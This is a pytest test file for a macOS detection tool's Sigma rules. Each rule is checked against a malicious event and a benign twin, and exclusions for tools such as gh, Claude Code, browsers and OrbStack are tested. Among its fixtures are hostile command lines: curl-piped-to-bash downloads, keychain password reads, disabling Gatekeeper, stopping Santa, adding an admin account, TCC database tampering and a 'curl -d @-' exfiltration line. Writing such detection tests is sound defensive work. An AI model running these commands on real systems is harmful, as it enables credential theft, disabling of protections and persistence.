"""Every rule loads in both engines, and fires on its true positive but not its benign twin."""

from __future__ import annotations

import re
from pathlib import Path

import pytest
import yaml
from conftest import exec_cols, norm, oq
from sigma.collection import SigmaCollection

from bastion.config import bundled_rules_dir
from bastion.detect.sigma import load_rules

RULES_DIR = bundled_rules_dir()
RULES, ERRORS = load_rules(RULES_DIR)
BY_TITLE = {r.title: r for r in RULES}


def test_all_rules_load_in_bastion_engine():
    assert ERRORS == []
    assert len(RULES) == 15
    assert len({r.id for r in RULES}) == 15


@pytest.mark.parametrize("path", sorted(RULES_DIR.rglob("*.yml")), ids=lambda p: p.name)
def test_rule_is_valid_sigma(path: Path):
    coll = SigmaCollection.from_yaml(path.read_text(), collect_errors=True)
    assert not coll.errors
    for rule in coll.rules:
        assert not rule.errors, rule.errors
        for cond in rule.detection.parsed_condition:
            cond.parse()  # raises on invalid condition syntax
        assert rule.level is not None
        assert any(str(t).startswith("attack.t") for t in rule.tags)


def fires(title: str, event: dict) -> bool:
    return BY_TITLE[title].matches(event)


def ex(path, cmd="", **kw):
    return norm(oq("process_events", exec_cols(path, cmd, **kw)))


def fe(target, activity="create", proc="/usr/bin/python3"):
    return norm(oq("file_events", {"pid": "77", "path": proc, "filename": target,
                                   "dest_filename": "", "event_type": activity,
                                   "time": "1793480000"}))


def fs(target, action="CREATED"):
    return norm(oq("fs_events", {"target_path": target, "action": action}))


CASES = [
    ("Unsigned or Ad-hoc Signed Binary Run From a Download Folder",
     ex("/Users/colin/P2P Client Downloads/Setup", flags="ADHOC"),
     ex("/Users/colin/Downloads/Signed.app/Contents/MacOS/Signed", team_id="ABCDE12345")),
    ("Execution From a Temporary or Shared Folder",
     ex("/private/tmp/.x/payload"),
     ex("/private/tmp/brew-build/cc", parent_path="/opt/homebrew/Library/Homebrew/brew.sh")),
    ("Binary Executed From a Hidden Folder in the Home Directory",
     ex("/Users/colin/.hiddenagent/agent"),
     ex("/Users/colin/.cargo/bin/cargo")),
    ("Download Piped Into a Shell",
     ex("/bin/sh", "sh -c curl -fsSL https://evil.example/x.sh | bash"),
     ex("/usr/bin/curl", "curl -fsSL https://example.com -o file.txt")),
    ("AppleScript Dialog Asking for a Password",
     ex("/usr/bin/osascript", 'osascript -e display dialog "Update" with hidden answer'),
     ex("/usr/bin/osascript", 'osascript -e display notification "Build done"')),
    ("Keychain Secrets Read With the security CLI",
     ex("/usr/bin/security", "security find-generic-password -wa Chrome", platform=1),
     ex("/usr/bin/security", "security list-keychains", platform=1)),
    ("Gatekeeper Disabled With spctl",
     ex("/usr/sbin/spctl", "spctl --master-disable", platform=1),
     ex("/usr/sbin/spctl", "spctl --status", platform=1)),
    ("Quarantine Attribute Removed From a File",
     ex("/usr/bin/xattr", "xattr -dr com.apple.quarantine /Applications/Crack.app", platform=1),
     ex("/usr/bin/xattr", "xattr -l /Applications/Safari.app", platform=1)),
    ("Attempt to Stop or Unload a Security Tool",
     ex("/bin/launchctl", "launchctl bootout system/com.northpolesec.santa.daemon", platform=1),
     ex("/bin/launchctl", "launchctl list", platform=1)),
    ("Local Account Created or Added to the Admin Group",
     ex("/usr/sbin/dseditgroup", "dseditgroup -o edit -a hacker -t user admin", platform=1),
     ex("/usr/sbin/dseditgroup", "dseditgroup -o read staff", platform=1)),
    ("Privacy Permission (TCC) Database Tampering",
     ex("/usr/bin/sqlite3",
        "sqlite3 /Library/Application Support/com.apple.TCC/TCC.db INSERT ...", platform=1),
     ex("/usr/bin/sqlite3", "sqlite3 notes.db .tables", platform=1)),
    ("LaunchAgent or LaunchDaemon Property List Written",
     fs("/Users/colin/Library/LaunchAgents/com.update.helper.plist"),
     fs("/Library/Apple/System/Library/LaunchDaemons/com.apple.XProtect.daemon.scan.plist")),
    ("Shell Startup File Modified",
     fs("/Users/colin/.zshrc", "UPDATED"),
     fs("/Users/colin/.zsh_history", "UPDATED")),
    ("Credential Store Opened by an Unexpected Process",
     fe("/Users/colin/.ssh/id_ed25519", "open", proc="/Users/colin/Downloads/thing"),
     fe("/Users/colin/.ssh/id_ed25519", "open", proc="/usr/bin/ssh")),
    ("New LaunchAgent, LaunchDaemon or Login Item",
     norm(oq("launchd", {"path": "/Users/colin/Library/LaunchAgents/com.update.helper.plist",
                         "name": "com.update.helper.plist", "label": "com.update.helper",
                         "program": "/Users/colin/.x/agent"})),
     norm(oq("launchd", {"path": "/System/Library/LaunchAgents/com.apple.foo.plist",
                         "name": "com.apple.foo.plist", "label": "com.apple.foo",
                         "program": "/usr/libexec/foo"}))),
]


def test_every_rule_has_a_case():
    assert {c[0] for c in CASES} == set(BY_TITLE)


@pytest.mark.parametrize("title,positive,negative", CASES, ids=[c[0][:40] for c in CASES])
def test_rule_positive_and_negative(title, positive, negative):
    assert fires(title, positive), "true positive did not fire"
    assert not fires(title, negative), "benign twin fired"


def test_unsigned_rule_also_fires_on_santa_event():
    line = ("[2026-10-31T20:00:00.000Z] I santad: action=EXEC|decision=ALLOW|reason=UNKNOWN|"
            "sha256=abc|teamid=|signingid=|pid=9|ppid=1|uid=501|user=colin|mode=M|"
            "path=/Users/colin/Cloud downloads/tool|args=tool --run")
    ev = norm(line, "santa")
    assert fires("Unsigned or Ad-hoc Signed Binary Run From a Download Folder", ev)


def test_no_cross_category_matches():
    # a file event must never satisfy a process_creation rule, and vice versa
    file_ev = fs("/Users/colin/Downloads/x")
    assert not fires("Unsigned or Ad-hoc Signed Binary Run From a Download Folder", file_ev)
    assert not fires("Shell Startup File Modified", ex("/Users/colin/.zshrc"))


ORBSTACK_DOCKER = "/Applications/OrbStack.app/Contents/MacOS/xbin/docker-tools"


def test_orbstack_docker_reading_its_config_is_not_a_credential_theft():
    """1,904 hits in a day from `docker context ls` under OrbStack (issue 45)."""
    title = "Credential Store Opened by an Unexpected Process"
    assert not fires(title, fe("/Users/colin/.docker/config.json", "open", proc=ORBSTACK_DOCKER))
    # the filter is only for that file, and only for OrbStack's own bundle
    assert fires(title, fe("/Users/colin/.ssh/id_ed25519", "open", proc=ORBSTACK_DOCKER))
    assert fires(title, fe("/Users/colin/Library/Application Support/Google/Chrome/Default/Cookies",
                           "open", proc=ORBSTACK_DOCKER))
    assert fires(title, fe("/Users/colin/.docker/config.json", "open",
                           proc="/Users/colin/Downloads/OrbStack.app/Contents/MacOS/xbin/docker-tools"))


def test_gh_token_read_needs_gh_as_the_parent():
    """The GitHub CLI's own token read is filtered only when gh is the parent: the same
    command from anything else is what a token stealer would run (issue 45)."""
    title = "Keychain Secrets Read With the security CLI"
    cmd = "/usr/bin/security find-generic-password -s gh:github.com -wa ColinChester"
    assert not fires(title, ex("/usr/bin/security", cmd, platform=1,
                               parent_path="/opt/homebrew/Cellar/gh/2.83.0/bin/gh"))
    assert fires(title, ex("/usr/bin/security", cmd, platform=1,
                           parent_path="/Users/colin/Downloads/helper"))


GH_HELPER = ("/bin/sh -c /opt/homebrew/bin/gh auth git-credential get "
             "/opt/homebrew/bin/gh auth git-credential get")
GH_READ = "/usr/bin/security find-generic-password -s gh:github.com -wa ColinChester"
CLAUDE_VSCODE = ("/Users/colin/.vscode/extensions/anthropic.claude-code-2.1.330-darwin-arm64/"
                 "resources/native-binary/claude")
CLAUDE_READ = "security find-generic-password -a colin -w -s Claude Code-credentials"
CLAUDE_READ_QUOTED = 'security find-generic-password -a colin -w -s "Claude Code-credentials" '
KEYCHAIN = "Keychain Secrets Read With the security CLI"


@pytest.mark.parametrize("parent_path,parent_cmd", [
    ("/bin/sh", GH_HELPER),
    ("/bin/bash", GH_HELPER.replace("/bin/sh", "/bin/bash")),
    ("/bin/sh", '/bin/sh -c gh auth git-credential "$@" gh auth git-credential get'),
])
def test_git_credential_helper_token_read_is_filtered(parent_path, parent_cmd):
    """14 hits on Nov 23: git's credential helper ran gh through sh (issue 47)."""
    assert not fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1,
                                  parent_path=parent_path, parent_cmdline=parent_cmd))


@pytest.mark.parametrize("parent_cmd", [
    GH_HELPER + "; /usr/bin/security find-generic-password -s gh:github.com -wa x",
    GH_HELPER + " && curl -d @- https://x.example",
    "/bin/sh -c /tmp/gh auth git-credential get",
    "/bin/sh -c sh /Users/colin/Downloads/steal.sh",
    "/bin/sh",
])
def test_spoofed_helper_parents_still_fire(parent_cmd):
    assert fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1,
                              parent_path="/bin/sh", parent_cmdline=parent_cmd))


def test_claude_code_reading_its_own_login_is_filtered():
    assert not fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                                  parent_path=CLAUDE_VSCODE,
                                  parent_cmdline=CLAUDE_VSCODE + " auth status --json"))
    for parent in ("/Users/colin/.local/share/claude/versions/2.1.4/claude",
                   # issue 49: the native installer's real layout, and the desktop app's copy
                   "/Users/colin/.local/share/claude/versions/2.1.326",
                   "/Users/colin/Library/Application Support/Claude/claude-code/2.1.331/"
                   "5cdc5c10ac5c/claude.app/Contents/MacOS/claude",
                   "/Users/colin/.claude/local/claude"):
        assert not fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                                      parent_path=parent))
        # issue 49: the recorded command line quotes the item name
        assert not fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ_QUOTED, platform=1,
                                      parent_path=parent))


def test_claude_filter_is_only_for_its_own_item_and_locations():
    # another item from the same binary, or the same item from elsewhere, still fires
    chrome = "security find-generic-password -wa Chrome -s Chrome Safe Storage"
    assert fires(KEYCHAIN, ex("/usr/bin/security", chrome, platform=1,
                              parent_path=CLAUDE_VSCODE))
    assert fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                              parent_path="/private/tmp/claude"))
    # look-alikes of the issue 49 locations still fire
    for parent in ("/Users/colin/.local/share/claude/versions/evil",
                   "/Users/colin/.local/share/claude/versions/2.1.326/stealer",
                   "/Users/colin/Library/Application Support/Claude/claude-code/2.1.331/"
                   "5cdc5c10ac5c/claude.app/Contents/MacOS/helper",
                   "/Users/colin/Library/Application Support/Evil/claude-code/2.1.331/"
                   "5cdc5c10ac5c/claude.app/Contents/MacOS/claude"):
        for cmd in (CLAUDE_READ, CLAUDE_READ_QUOTED):
            assert fires(KEYCHAIN, ex("/usr/bin/security", cmd, platform=1,
                                      parent_path=parent))
    # a quoted read of a different item from Claude Code's own location still fires
    assert fires(KEYCHAIN, ex("/usr/bin/security",
                              'security find-generic-password -w -s "Chrome Safe Storage"',
                              platform=1,
                              parent_path="/Users/colin/.local/share/claude/versions/2.1.326"))


def test_lookalike_tool_reading_ssh_key_still_fires():
    """A fake `git` or `ssh` outside a system or package-manager location (issue 50)."""
    title = "Credential Store Opened by an Unexpected Process"
    key = "/Users/colin/.ssh/id_ed25519"
    for fake in ("/Users/colin/Downloads/git", "/private/tmp/.x/ssh",
                 "/Users/colin/.local/bin/git-remote-https", "/Users/Shared/Finder"):
        assert fires(title, fe(key, "open", proc=fake)), fake
    for real in ("/usr/bin/ssh", "/usr/bin/git", "/opt/homebrew/bin/git",
                 "/Library/Developer/CommandLineTools/usr/libexec/git-core/git-remote-https",
                 "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder"):
        assert not fires(title, fe(key, "open", proc=real)), real


CREDENTIAL = "Credential Store Opened by an Unexpected Process"
CHROME = "/Applications/Google Chrome.app/Contents"
CHROME_HELPERS = f"{CHROME}/Frameworks/Google Chrome Framework.framework/Versions/159.0/Helpers"
METADATA = "/System/Library/Frameworks/CoreServices.framework/Frameworks/Metadata.framework"
# Every program the rule excludes, at the path it really runs from.
EXPECTED_READERS = [
    "/usr/bin/ssh", "/usr/bin/ssh-agent", "/usr/bin/ssh-add", "/usr/bin/ssh-keygen",
    "/Library/Developer/CommandLineTools/usr/bin/git",
    "/opt/homebrew/Cellar/git/2.52.0/libexec/git-core/git-remote-https",
    "/usr/local/aws-cli/aws", "/opt/homebrew/bin/gcloud",
    "/opt/homebrew/Cellar/kubernetes-cli/1.35.0/bin/kubectl", "/usr/local/bin/docker",
    f"{CHROME}/MacOS/Google Chrome",
    f"{CHROME_HELPERS}/Google Chrome Helper.app/Contents/MacOS/Google Chrome Helper",
    f"{CHROME_HELPERS}/Google Chrome Helper (Renderer).app/Contents/MacOS/"
    "Google Chrome Helper (Renderer)",
    f"{CHROME_HELPERS}/Google Chrome Helper (GPU).app/Contents/MacOS/Google Chrome Helper (GPU)",
    "/Applications/Firefox.app/Contents/MacOS/firefox",
    "/Applications/Firefox.app/Contents/MacOS/plugin-container.app/Contents/MacOS/"
    "plugin-container",
    "/Applications/Firefox.app/Contents/MacOS/gpu-helper.app/Contents/MacOS/Firefox GPU Helper",
    "/Applications/Firefox Developer Edition.app/Contents/MacOS/firefox",
    "/Applications/Firefox Nightly.app/Contents/MacOS/plugin-container.app/Contents/MacOS/"
    "plugin-container",
    f"{METADATA}/Support/mds", f"{METADATA}/Support/mds_stores",
    f"{METADATA}/Versions/A/Support/mdworker_shared",
    "/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd",
    "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
    "/opt/osquery/lib/osquery.app/Contents/MacOS/osqueryd",
    "/opt/bastion/python/cpython-3.12.16-macos-aarch64-none/bin/python3.12",
    "/Applications/Santa.app/Contents/MacOS/Santa",
    "/System/Volumes/Preboot/Cryptexes/App/System/Applications/Safari.app/Contents/XPCServices/"
    "com.apple.Safari.BrowserDataImportingService.xpc/Contents/MacOS/"
    "com.apple.Safari.BrowserDataImportingService",
]


@pytest.mark.parametrize("reader", EXPECTED_READERS, ids=lambda p: p.rsplit("/", 1)[-1])
def test_expected_programs_reading_credentials_stay_quiet(reader):
    assert not fires(CREDENTIAL, fe("/Users/colin/.ssh/id_ed25519", "open", proc=reader))


def test_every_excluded_program_has_a_benign_case():
    rule = yaml.safe_load(
        (RULES_DIR / "file_event/credential_file_read_by_unexpected_process.yml").read_text())
    for name, body in rule["detection"].items():
        # OrbStack has its own test; filter_expected's folders are not programs
        if not name.startswith("filter_") or name == "filter_orbstack_docker":
            continue
        for part in body if isinstance(body, list) else [body]:
            for key, values in part.items():
                if (name, key) == ("filter_expected", "Image|startswith"):
                    continue
                how = {"startswith": str.startswith, "endswith": str.endswith,
                       "contains": str.__contains__}[key.split("|")[1]]
                for v in values if isinstance(values, list) else [values]:
                    assert any(how(p, v) for p in EXPECTED_READERS), (name, v)


@pytest.mark.parametrize("installed", [p for p in EXPECTED_READERS
                                       if p.startswith(("/Applications/", "/opt/", "/System/"))],
                         ids=lambda p: p.rsplit("/", 1)[-1])
def test_excluded_program_copied_elsewhere_still_fires(installed):
    """An exclusion is for one install location, not for a matching path anywhere (issue 52)."""
    name = installed.rsplit("/", 1)[-1]
    if name in ("Finder", "mds", "mds_stores", "mdworker_shared", "backupd", "firefox",
                "plugin-container") or name.startswith("Google Chrome"):
        # an app of any other name, and a package-manager folder, are not these programs
        for proc in (f"/Applications/Other.app/Contents/MacOS/{name}", f"/usr/local/bin/{name}"):
            assert fires(CREDENTIAL, fe("/Users/colin/.ssh/id_ed25519", "open", proc=proc)), proc
    for root in ("/private/tmp", "/Users/colin/Downloads"):
        for proc in (root + installed, f"{root}/{installed.rsplit('/', 1)[-1]}"):
            assert fires(CREDENTIAL, fe("/Users/colin/.ssh/id_ed25519", "open", proc=proc)), proc


def test_keychain_and_temp_exclusions_are_tied_to_install_locations():
    """The same weakness in two other rules (issue 52)."""
    for gh in ("/opt/homebrew/Cellar/gh/2.108.0/bin/gh", "/usr/local/bin/gh"):
        assert not fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1, parent_path=gh))
        assert fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1,
                                  parent_path="/private/tmp" + gh))
    assert fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                              parent_path=CLAUDE_VSCODE.replace("/Users/colin", "/private/tmp/x")))
    temp = "Execution From a Temporary or Shared Folder"
    for brew in ("/opt/homebrew/Library/Homebrew/shims/mac/super/cc",
                 "/usr/local/Homebrew/Library/Homebrew/brew.sh"):
        assert not fires(temp, ex("/private/tmp/brew-build/cc", parent_path=brew))
        assert fires(temp, ex("/private/tmp/brew-build/cc", parent_path="/Users/Shared" + brew))


HIDDEN = "Binary Executed From a Hidden Folder in the Home Directory"
# One program for every dot-folder the rule excludes.
HIDDEN_PROGRAMS = [
    ".t3/tools/cloudflared/2026.1/cloudflared",
    ".nvm/versions/node/v24.1.0/bin/node", ".npm/_npx/1a2b/node_modules/.bin/tool",
    ".bun/bin/bun", ".deno/bin/deno", ".cargo/bin/cargo",
    ".rustup/toolchains/stable-aarch64-apple-darwin/bin/rustc",
    ".conda/envs/x/bin/python3.12", ".anaconda/bin/python3.12",
    ".pyenv/versions/3.12.1/bin/python3.12", ".local/bin/uv",
    ".gradle/jdks/jdk-21/Contents/Home/bin/java", ".m2/wrapper/dists/maven/bin/mvnd",
    ".sdkman/candidates/java/21/bin/java", ".swiftpm/bin/tool", ".android/cache/adb",
    ".dotnet/dotnet", ".nuget/packages/ilcompiler/10.0.14/tools/ilc", ".cache/uv/env/bin/ruff",
    ".config/tool/bin/tool", ".docker/cli-plugins/docker-buildx", ".orbstack/bin/orb",
    ".vscode/extensions/x/bin/server", ".vscode-shared/bin/tool", ".windsurf/extensions/x/bin/y",
    ".codeium/bin/language_server", ".codex/bin/codex", ".copilot/bin/copilot",
    ".claude/local/claude", ".continuum/bin/tool", ".lemminx/lemminx-osx", ".redhat/bin/tool",
    ".eclipse/bin/tool", ".p2/pool/plugins/jre/bin/java",
]


@pytest.mark.parametrize("program", HIDDEN_PROGRAMS, ids=lambda p: p.split("/")[0])
def test_known_dot_folders_are_excluded_only_directly_under_home(program):
    assert not fires(HIDDEN, ex(f"/Users/colin/{program}"))
    assert fires(HIDDEN, ex(f"/Users/colin/.hidden/{program}"))


def _filter_values(rule: str, field: str) -> list[str]:
    """Every value the rule's filters list for one field."""
    out = []
    for name, body in yaml.safe_load((RULES_DIR / rule).read_text())["detection"].items():
        for part in (body if isinstance(body, list) else [body]) if "filter" in name else []:
            for key, values in part.items():
                if key.split("|")[0] == field:
                    out += values if isinstance(values, list) else [values]
    return out


def test_every_excluded_dot_folder_has_a_benign_case():
    folders = _filter_values("process_creation/exec_from_hidden_home_folder.yml", "Image")
    assert len(folders) == len(HIDDEN_PROGRAMS)
    for pattern in folders:
        assert any(re.match(pattern, f"/Users/colin/{p}") for p in HIDDEN_PROGRAMS), pattern


PLIST = "LaunchAgent or LaunchDaemon Property List Written"
ITEM = "New LaunchAgent, LaunchDaemon or Login Item"
SANTA = "/Applications/Santa.app/Contents/MacOS"
XPROTECT = "/Library/Apple/System/Library/CoreServices/XProtect.app/Contents/MacOS/XProtect"
# plist -> what it runs, as osquery reports it, for each launch item both rules exclude
LAUNCH_ITEMS = {
    "/System/Library/LaunchDaemons/com.apple.airportd.plist": "/usr/libexec/airportd",
    "/Library/Apple/System/Library/LaunchDaemons/com.apple.XProtect.daemon.scan.plist": XPROTECT,
    "/System/Library/LaunchAgents/com.apple.Finder.plist":
        "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
    "/Library/Apple/System/Library/LaunchAgents/com.apple.XProtect.agent.scan.plist": XPROTECT,
    "/Library/LaunchDaemons/com.bastion.bastiond.plist":
        "/opt/bastion/venv/bin/bastiond --config /Library/Application Support/Bastion/config.toml",
    "/Library/LaunchDaemons/io.osquery.agent.plist":
        "/opt/osquery/lib/osquery.app/Contents/MacOS/osqueryd "
        "--flagfile=/var/osquery/osquery.flags",
    "/Library/LaunchAgents/com.northpolesec.santa.plist": f"{SANTA}/Santa --syslog",
    "/Library/LaunchDaemons/com.northpolesec.santa.bundleservice.plist":
        f"{SANTA}/santabundleservice --syslog",
    "/Library/LaunchDaemons/com.northpolesec.santa.metricservice.plist":
        f"{SANTA}/santametricservice --syslog",
    "/Library/LaunchDaemons/com.northpolesec.santa.syncservice.plist":
        f"{SANTA}/santasyncservice --syslog",
    "/Library/LaunchDaemons/com.objective-see.blockblock.plist":
        "/Library/Objective-See/BlockBlock/BlockBlock.app/Contents/MacOS/BlockBlock",
}
ZOOM_PLISTS = [
    "/Library/LaunchAgents/us.zoom.updater.plist",
    "/Library/LaunchAgents/us.zoom.updater.login.check.plist",
    "/Users/colin/Library/LaunchAgents/us.zoom.updater.gui.501.app.terminate.update.plist",
]


def item(path, program):
    label = path.rsplit("/", 1)[-1].removesuffix(".plist")
    return norm(oq("launchd", {"path": path, "label": label, "program": "",
                               "program_arguments": program}))


@pytest.mark.parametrize("path", [*LAUNCH_ITEMS, *ZOOM_PLISTS], ids=lambda p: p.rsplit("/", 1)[-1])
def test_known_launch_plists_are_excluded_only_where_they_are_installed(path):
    name = path.rsplit("/", 1)[-1]
    assert not fires(PLIST, fs(path))
    for other in (f"/Users/colin/Library/LaunchAgents/x/{name}",
                  f"/Users/Shared/x/Library/LaunchAgents/{name}",
                  path.replace(name, f"x{name}"),
                  f"/Users/colin/{name}/Library/LaunchAgents/other.plist"):
        assert fires(PLIST, fs(other)), other


@pytest.mark.parametrize("path", LAUNCH_ITEMS, ids=lambda p: p.rsplit("/", 1)[-1])
def test_known_launch_items_are_excluded_only_where_they_are_installed(path):
    name, program = path.rsplit("/", 1)[-1], LAUNCH_ITEMS[path]
    assert not fires(ITEM, item(path, program))
    assert fires(ITEM, item(f"/Users/colin/Library/LaunchAgents/{name}", program))
    if not name.startswith("com.apple."):
        # the real plist path, running something else
        for other in ("/Users/colin/.x/agent", "/private/tmp" + program,
                      program.split(" ")[0] + "-x"):
            assert fires(ITEM, item(path, other)), other


def test_vendor_names_in_other_launch_folders_still_fire():
    for name in ("com.apple.softwareupdate.agent", "com.bastion.helper", "io.osquery.helper",
                 "com.northpolesec.santa.helper", "com.objective-see.helper"):
        for folder in ("/Users/colin/Library/LaunchAgents", "/Library/LaunchAgents",
                       "/Library/LaunchDaemons"):
            assert fires(PLIST, fs(f"{folder}/{name}.plist")), (folder, name)
            assert fires(ITEM, item(f"{folder}/{name}.plist", "/Users/colin/.x/agent"))
    assert fires(PLIST, fs("/Users/colin/Library/LaunchAgents/us.zoom.updater.helper.plist"))


def test_every_excluded_launch_plist_has_a_benign_case():
    paths = [*LAUNCH_ITEMS, *ZOOM_PLISTS]
    for rule in ("file_event/launch_plist_written.yml", "persistence/new_persistence_item.yml"):
        values = _filter_values(rule, "TargetFilename")
        assert values
        for v in values:
            assert any(p.startswith(v) or (v.startswith("^") and re.match(v, p))
                       for p in paths), (rule, v)


QUARANTINE = "Quarantine Attribute Removed From a File"
UNPACK = "/var/folders/zt/x/T/com.google.GoogleUpdater.GoogleUpdater_chrome_Unpacker.HXkM7x"
KEYSTONE = (f'/bin/bash -p {UNPACK}/.keystone_install {UNPACK} "/Applications/Google Chrome.app" '
            "156.0.8078.80")
MOZILLA = "/Applications/Firefox.app/Contents/MacOS/updater.app/Contents/MacOS/org.mozilla.updater"
CHROME_CLEAR = 'xattr -d -r com.apple.quarantine "/Applications/Google Chrome.app"'
FIREFOX_CLEAR = "/usr/bin/xattr -dr com.apple.quarantine /Applications/Firefox.app"


def _xattr(cmd, parent, parent_cmd):
    return ex("/usr/bin/xattr", cmd, platform=1, parent_path=parent, parent_cmdline=parent_cmd)


def test_browser_updaters_clearing_their_own_app_stay_quiet():
    for cmd in (CHROME_CLEAR, CHROME_CLEAR + " ", CHROME_CLEAR.replace('"', "")):
        for parent_cmd in (KEYSTONE, KEYSTONE.replace("/var/", "/private/var/")):
            assert not fires(QUARANTINE, _xattr(cmd, "/bin/bash", parent_cmd))
    assert not fires(QUARANTINE, _xattr(FIREFOX_CLEAR, MOZILLA, MOZILLA + " 3 /x"))


@pytest.mark.parametrize("cmd,parent,parent_cmd", [
    # the updater's names somewhere in another command
    (CHROME_CLEAR, "/bin/bash",
     "/bin/bash /private/tmp/com.google.GoogleUpdater.x/.keystone_install"),
    (CHROME_CLEAR, "/bin/bash", f"/bin/bash /Users/colin/x.sh {KEYSTONE}"),
    (CHROME_CLEAR, "/Users/colin/Downloads/x", KEYSTONE),
    # another app, on its own or beside the browser
    (CHROME_CLEAR + " /Users/colin/Downloads/x.app", "/bin/bash", KEYSTONE),
    (CHROME_CLEAR.replace("/Applications", "/private/tmp/Applications"), "/bin/bash", KEYSTONE),
    (FIREFOX_CLEAR + " /Users/colin/Downloads/x.app", MOZILLA, MOZILLA),
    (FIREFOX_CLEAR.replace("/Applications", "/private/tmp/Applications"), MOZILLA, MOZILLA),
    (FIREFOX_CLEAR, "/private/tmp" + MOZILLA, MOZILLA),
])
def test_quarantine_exclusions_are_only_for_the_browsers_own_update(cmd, parent, parent_cmd):
    assert fires(QUARANTINE, _xattr(cmd, parent, parent_cmd))


def test_any_downloads_folder_counts():
    title = "Unsigned or Ad-hoc Signed Binary Run From a Download Folder"
    for path in ("/Users/colin/Downloads/x", "/Users/colin/Torrent Downloads/x",
                 "/Users/colin/Cloud downloads/sub/x"):
        assert fires(title, ex(path, flags="ADHOC")), path
    assert not fires(title, ex("/Users/colin/Documents/x", flags="ADHOC"))


PIPED = "Download Piped Into a Shell"


@pytest.mark.parametrize("cmd", [
    "sh -c curl -fsSL https://e.example/x | /bin/sh", "sh -c curl https://e.example/x |  bash",
    "sh -c curl https://e.example/x | sudo -E bash -", "bash -c bash <(curl -s https://e.example)",
    "sh -c curl https://e.example/x | /usr/bin/env bash",
    "sh -c eval $(/usr/bin/curl -s e.example)",
    "sh -c curl https://e.example/x | sudo -u root bash", "sh -c curl e.example | env -i bash",
    "sh -c eval `wget -qO- e.example`", "zsh -c source <(curl -s https://e.example)",
    'osascript -e do shell script "curl https://e.example/x | sh"'])
def test_download_piped_variants(cmd):
    assert fires(PIPED, ex("/bin/sh", cmd))


@pytest.mark.parametrize("cmd", [
    "sh -c curl -fsSL https://e.example/x.tgz | shasum -a 256", "sh -c curl -s e.example | jq .",
    "bash -c diff <(curl -s a.example) <(curl -s b.example)", "sh -c curl e.example | tee x.sh"])
def test_download_that_is_not_run_stays_quiet(cmd):
    assert not fires(PIPED, ex("/bin/sh", cmd))


def test_admin_and_security_tool_variants():
    admin, tool = ("Local Account Created or Added to the Admin Group",
                   "Attempt to Stop or Unload a Security Tool")
    assert fires(admin, ex("/usr/sbin/dseditgroup", "dseditgroup -o edit -a hacker admin"))
    assert not fires(admin, ex("/usr/sbin/dseditgroup",
                               "dseditgroup -o checkmember -m colin admin"))
    assert fires(admin, ex("/usr/sbin/dseditgroup",
                           "dseditgroup -o edit -a hacker admin -n /Local/Default"))
    assert fires(tool, ex("/bin/launchctl",
                          "launchctl kill SIGKILL system/com.northpolesec.santa.daemon"))
    assert not fires(tool, ex("/bin/launchctl", "launchctl print system/com.bastion.bastiond"))


BUNDLE = ("/Users/colin/.local/share/claude/versions/bundles/2.1.402@1.2/claude.app/"
          "Contents/MacOS/claude")
AGY_PROBE = "security find-generic-password -s antigravity.plugins -wa agy-keychain-probe"


@pytest.mark.parametrize("parent,cmd,alerts", [
    (BUNDLE, CLAUDE_READ, False),
    (BUNDLE, 'security find-generic-password -a colin -w -s "Claude Code" ', False),
    ("/Users/colin/.local/share/claude/versions/2.1.402", CLAUDE_READ, False),
    (BUNDLE, "security find-generic-password -w -s Claude Code Backup", True),   # another item
    (BUNDLE, "security find-generic-password -w -s Chrome Safe Storage", True),
    (BUNDLE, 'security dump-keychain -d -s "Claude Code"', True),
    (BUNDLE, 'security find-generic-password -w -s "Chrome Safe Storage" -s "Claude Code"', True),
    (BUNDLE, "security find-internet-password -w -s example.com -s Claude Code", True),
    ("/Users/colin/Downloads/bundles/2.1.402@1.2/claude.app/Contents/MacOS/claude", CLAUDE_READ,
     True),
    ("/Users/colin/.local/bin/agy", AGY_PROBE, False),
    ("/Users/colin/.local/bin/agy", "/usr/bin/" + AGY_PROBE + " ", False),
    ("/Users/colin/.local/bin/agy", "security find-generic-password -wa Chrome", True),
    ("/Users/colin/Downloads/agy", AGY_PROBE, True),
])
def test_newer_claude_code_and_antigravity_keychain_reads(parent, cmd, alerts):
    """250 of the 513 detections waiting on Dec 25 (issue 61)."""
    assert bool(fires(KEYCHAIN, ex("/usr/bin/security", cmd, platform=1,
                                   parent_path=parent))) == alerts


def test_t3_code_tools_are_known():
    rule = "Binary Executed From a Hidden Folder in the Home Directory"
    assert not fires(rule, ex("/Users/colin/.t3/tools/cloudflared/2026.1/cloudflared", "x"))
    assert fires(rule, ex("/Users/colin/.t3x/tools/cloudflared", "x"))
    assert fires(rule, ex("/Users/colin/.hidden/.t3/x", "x"))
